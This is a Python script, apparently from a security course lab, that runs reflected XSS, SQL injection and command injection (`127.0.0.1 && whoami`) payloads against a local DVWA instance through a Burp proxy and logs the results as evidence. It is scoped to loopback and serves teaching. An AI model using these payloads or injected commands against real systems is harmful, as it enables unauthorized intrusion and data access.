#!/usr/bin/env python3
"""Executa verificações controladas do DVWA exclusivamente via proxy local Burp."""
from datetime import datetime, timezone
from pathlib import Path
import re
import sys

import requests

BASE = "http://127.0.0.1:18081"
PROXY = "http://127.0.0.1:8080"
OUT = Path(__file__).parent / "evidencias"

CASES = {
    "xss": ("GET", "/vulnerabilities/xss_r/", {"name": "<img src=x onerror=alert(1)>", "Submit": "Submit"}, "<img src=x onerror=alert(1)>", "reflexão do payload HTML"),
    "sqli": ("GET", "/vulnerabilities/sqli/", {"id": "1' OR '1'='1", "Submit": "Submit"}, "First name:", "retorno de registros SQL"),
    "command_injection": ("POST", "/vulnerabilities/exec/", {"ip": "127.0.0.1 && whoami", "Submit": "Submit"}, "www-data", "saída de whoami no servidor"),
}


def token(body):
    match = re.search(r'name=[\'"]user_token[\'"]\s+value=[\'"]([^\'"]+)', body)
    return match.group(1) if match else ""


def main():
    name = sys.argv[1] if len(sys.argv) > 1 else "all"
    name = "command_injection" if name == "command" else name
    names = list(CASES) if name == "all" else [name]
    if any(case not in CASES for case in names):
        raise SystemExit("Uso: execute.py [all|xss|sqli|command_injection]")

    session = requests.Session()
    session.trust_env = False
    session.proxies = {"http": PROXY, "https": PROXY}
    session.headers["User-Agent"] = "DCC075-DVWA-Burp-Lab/1.0"

    print("DCC075 — Burp Suite + DVWA (laboratório local)")
    print(f"Alvo permitido : {BASE}")
    print(f"Proxy Burp     : {PROXY}")
    print("Escopo          : loopback; tráfego enviado pelo listener HTTP local do Burp")
    print()

    response = session.get(BASE + "/login.php", timeout=30)
    response.raise_for_status()
    response = session.post(BASE + "/login.php", data={
        "username": "admin", "password": "password", "Login": "Login",
        "user_token": token(response.text),
    }, timeout=30)
    response.raise_for_status()
    if "login.php" in response.url:
        raise RuntimeError("Falha no login DVWA")
    response = session.get(BASE + "/security.php", params={
        "security": "low", "seclev_submit": "Submit",
    }, timeout=30)
    response.raise_for_status()
    if session.cookies.get("security") != "low":
        raise RuntimeError("DVWA não confirmou nível Low")
    print("[OK] Login admin e nível de segurança Low confirmados via Burp.")
    print()

    failures = []
    for case in names:
        method, path, data, marker, description = CASES[case]
        print(f"$ {method} {path}")
        print(f"  objetivo: {description}")
        started = datetime.now(timezone.utc).isoformat(timespec="seconds")
        if method == "GET":
            response = session.get(BASE + path, params=data, timeout=30)
        else:
            response = session.post(BASE + path, data=data, timeout=30)
        present = marker in response.text
        passed = response.status_code == 200 and present
        print(f"  HTTP {response.status_code}")
        print(f"  indicador: {'PRESENTE' if present else 'AUSENTE'} — {marker}")
        print(f"  resultado: {'SUCESSO' if passed else 'FALHA'}")
        print()

        (OUT / f"burp_{case}_resposta.html").write_text(response.text, encoding="utf-8")
        (OUT / f"burp_{case}.txt").write_text(
            "Execução pelo proxy local do Burp Suite\n"
            f"Data UTC: {started}\nAlvo: {BASE}\nProxy: {PROXY}\n"
            f"Requisição: {method} {path}\nHTTP: {response.status_code}\n"
            f"Indicador: {marker}\nIndicador presente: {present}\n",
            encoding="utf-8",
        )
        if not passed:
            failures.append(case)

    if failures:
        raise SystemExit("Falharam: " + ", ".join(failures))
    print("Concluído: todas as respostas chegaram pelo proxy local e exibiram os indicadores esperados.")


if __name__ == "__main__":
    main()
